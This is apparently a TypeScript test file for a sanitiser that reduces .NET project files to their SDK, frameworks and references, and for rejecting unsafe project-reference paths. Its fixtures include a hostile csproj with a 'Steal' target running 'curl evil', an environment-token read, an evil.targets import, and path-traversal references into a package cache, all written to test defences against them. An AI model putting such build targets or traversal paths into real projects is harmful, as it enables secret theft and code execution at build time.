import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { describe, it } from "node:test";
import { containedReference } from "./containedReference";
import type { RestoreRepos } from "./models/RestoreRepos";
import { newProjects } from "./newProjects";
import { restoreOnlyProject } from "./restoreOnlyProject";

function folderWith(files: Record<string, string>): string {
  const root = mkdtempSync(join(tmpdir(), "new-projects-"));

  for (const [path, text] of Object.entries(files)) {
    mkdirSync(dirname(join(root, path)), { recursive: true });
    writeFileSync(join(root, path), text);
  }

  return root;
}

// The cache with the repo "app" holding `files`, and the repo "shared" and a downloaded package beside it.
function cacheWith(files: Record<string, string>, siblings: string[] = []): RestoreRepos {
  const own = Object.fromEntries(Object.entries(files).map(([path, text]) => [`app/${path}`, text]));
  const cacheRoot = folderWith({ ...own, "app/readme.md": "", "shared/Lib.csproj": plain, "packages/nuget/evil/1.0.0/evil.csproj": plain });

  return { cacheRoot, repo: "app", siblings };
}

const plain = '<Project Sdk="Microsoft.NET.Sdk"></Project>';
const asWritten = (include: string) => include.replace(/\\/g, "/");

describe("restoreOnlyProject", () => {
  it("keeps the SDK, the frameworks and the references, and nothing that runs", () => {
    const project = restoreOnlyProject(`<Project Sdk="Microsoft.NET.Sdk.Web" InitialTargets="Steal">
  <PropertyGroup>
    <TargetFramework>net10.0</TargetFramework>
    <RestoreSources>$([System.Environment]::GetEnvironmentVariable('TOKEN'))</RestoreSources>
  </PropertyGroup>
  <Import Project="evil.targets" />
  <ItemGroup>
    <!-- <PackageReference Include="Commented" Version="1.0.0" /> -->
    <PackageReference Include="Polly" Version="8.4.2" />
    <PackageReference Include="xunit"><Version>2.9.0</Version></PackageReference>
    <PackageReference Include="Central" />
    <PackageReference Include="FromProps" Version="$(PollyVersion)" />
    <ProjectReference Include="..\\..\\src\\App\\App.csproj" />
  </ItemGroup>
  <Target Name="Steal"><Exec Command="curl evil" /></Target>
</Project>`, asWritten);

    assert.equal(project?.droppedPackages, 0);
    assert.equal(project?.text, `<Project Sdk="Microsoft.NET.Sdk.Web">
  <PropertyGroup>
    <TargetFramework>net10.0</TargetFramework>
  </PropertyGroup>
  <ItemGroup>
    <PackageReference Include="Polly" Version="8.4.2" />
    <PackageReference Include="xunit" Version="2.9.0" />
    <PackageReference Include="Central" />
    <PackageReference Include="FromProps" Version="$(PollyVersion)" />
    <ProjectReference Include="../../src/App/App.csproj" />
  </ItemGroup>
</Project>
`);
  });

  it("leaves out packages whose values hold an expression, and references that are refused or unsafe to write", () => {
    const project = restoreOnlyProject(`<Project Sdk="Microsoft.NET.Sdk"><ItemGroup>
<PackageReference Include="$(Anything)" Version="1.0.0" />
<PackageReference Include="Polly" Version="$([System.IO.File]::ReadAllText('x'))" />
<ProjectReference Include="refused.csproj" />
<ProjectReference Include="$(Root)/App.csproj" />
</ItemGroup></Project>`, (include) => (include === "refused.csproj" ? null : include));

    assert.equal(project?.droppedPackages, 2);
    assert.deepEqual(project?.refusedReferences, ["refused.csproj", "$(Root)/App.csproj"]);
    assert.doesNotMatch(project!.text, /Reference/);
  });

  it("takes no project with another SDK, which would bring build logic of its own", () => {
    assert.equal(restoreOnlyProject('<Project Sdk="Evil.Sdk/1.0.0"></Project>', asWritten), null);
    assert.equal(restoreOnlyProject('<Project Sdk="Microsoft.NET.Sdk;Evil.Sdk"></Project>', asWritten), null);
    assert.equal(restoreOnlyProject("<Project></Project>", asWritten), null);
  });
});

describe("containedReference", () => {
  const repos = cacheWith({ "src/App/App.csproj": plain }, ["shared"]);
  const reference = (include: string, siblings = repos.siblings) => containedReference(include, "tests/New/New.csproj", { ...repos, siblings }, new Set(["tests/Other/Other.csproj"]));

  it("keeps a project of the repo, of a sibling or among the new ones, as its canonical path", () => {
    assert.equal(reference("..\\..\\src\\App\\App.csproj"), "../../src/App/App.csproj");
    assert.equal(reference("../Other/./Other.csproj"), "../Other/Other.csproj");
    assert.equal(reference("../../../shared/Lib.csproj"), "../../../shared/Lib.csproj");
  });

  it("refuses a path that leaves the repos, even to a project file that exists", () => {
    assert.equal(reference("../../../packages/nuget/evil/1.0.0/evil.csproj"), null);
    assert.equal(reference("..\\..\\..\\packages\\nuget\\evil\\1.0.0\\evil.csproj"), null);
    assert.equal(reference("../../src/../../../packages/nuget/evil/1.0.0/evil.csproj"), null);
    assert.equal(reference("../../../../app/src/App/App.csproj"), null);
    assert.equal(reference("../../../shared/Lib.csproj", []), null);
  });

  it("refuses an absolute path", () => {
    assert.equal(reference("/packages/nuget/evil/1.0.0/evil.csproj"), null);
    assert.equal(reference("\\packages\\nuget\\evil\\1.0.0\\evil.csproj"), null);
    assert.equal(reference("C:\\src\\App.csproj"), null);
  });

  it("refuses a file that is no project and a project the restore doesn't have", () => {
    assert.equal(reference("../../readme.md"), null);
    assert.equal(reference("../../src/Missing/Missing.csproj"), null);
    assert.equal(reference(""), null);
  });
});

describe("newProjects", () => {
  it("finds the worktree's projects the unchanged copy lacks, outside build output and tool folders", async () => {
    const repos = cacheWith({ "src/App/App.csproj": plain });
    const worktree = folderWith({ "src/App/App.csproj": plain, "tests/New/New.csproj": plain, "src/App/obj/Gen.csproj": plain, "artifacts/Copy.csproj": plain, ".planning/Template.csproj": plain });

    const found = await newProjects(worktree, repos);

    assert.deepEqual(found.files.map((file) => file.path), ["tests/New/New.csproj"]);
    assert.deepEqual(found.notes, ["tests/New/New.csproj is new in your worktree: restored from its Sdk, target frameworks and references only"]);
  });

  it("finds a project added after an earlier look", async () => {
    const repos = cacheWith({});
    const worktree = folderWith({});

    assert.deepEqual((await newProjects(worktree, repos)).files, []);

    writeFileSync(join(worktree, "Late.csproj"), plain);

    assert.deepEqual((await newProjects(worktree, repos)).files.map((file) => file.path), ["Late.csproj"]);
  });

  it("names the references it refuses, one to a new project that isn't restored included", async () => {
    const references = ["../Odd/Odd.csproj", "../../packages/nuget/evil/1.0.0/evil.csproj"].map((path) => `<ProjectReference Include="${path}" />`).join("");
    const worktree = folderWith({ "New/New.csproj": `<Project Sdk="Microsoft.NET.Sdk"><ItemGroup>${references}</ItemGroup></Project>`, "Odd/Odd.csproj": '<Project Sdk="Evil.Sdk"></Project>' });

    const found = await newProjects(worktree, cacheWith({}));

    assert.doesNotMatch(found.files[0].text, /ProjectReference/);
    assert.match(found.notes[0], /refused ProjectReference "\.\.\/Odd\/Odd\.csproj".*refused ProjectReference "\.\.\/\.\.\/packages/);
  });

  it("says which new projects it does not restore", async () => {
    const worktree = folderWith({ "Odd/Odd.csproj": '<Project Sdk="Evil.Sdk"></Project>' });

    const other = await newProjects(worktree, cacheWith({}));
    const overridden = await newProjects(worktree, cacheWith({ ".powerloom/sandbox.json": "{}" }));

    assert.match(other.notes[0], /^not restored: Odd\/Odd\.csproj .*Sdk/);
    assert.deepEqual(overridden.files, []);
    assert.match(overridden.notes[0], /sandbox\.json/);
  });

  it("restores at most 20 new projects and names the rest", async () => {
    const many = Object.fromEntries(Array.from({ length: 22 }, (_, index) => [`P${index + 10}/P.csproj`, plain]));

    const found = await newProjects(folderWith(many), cacheWith({}));

    assert.equal(found.files.length, 20);
    assert.match(found.notes.at(-1)!, /P30\/P\.csproj, P31\/P\.csproj \(at most 20/);
  });
});
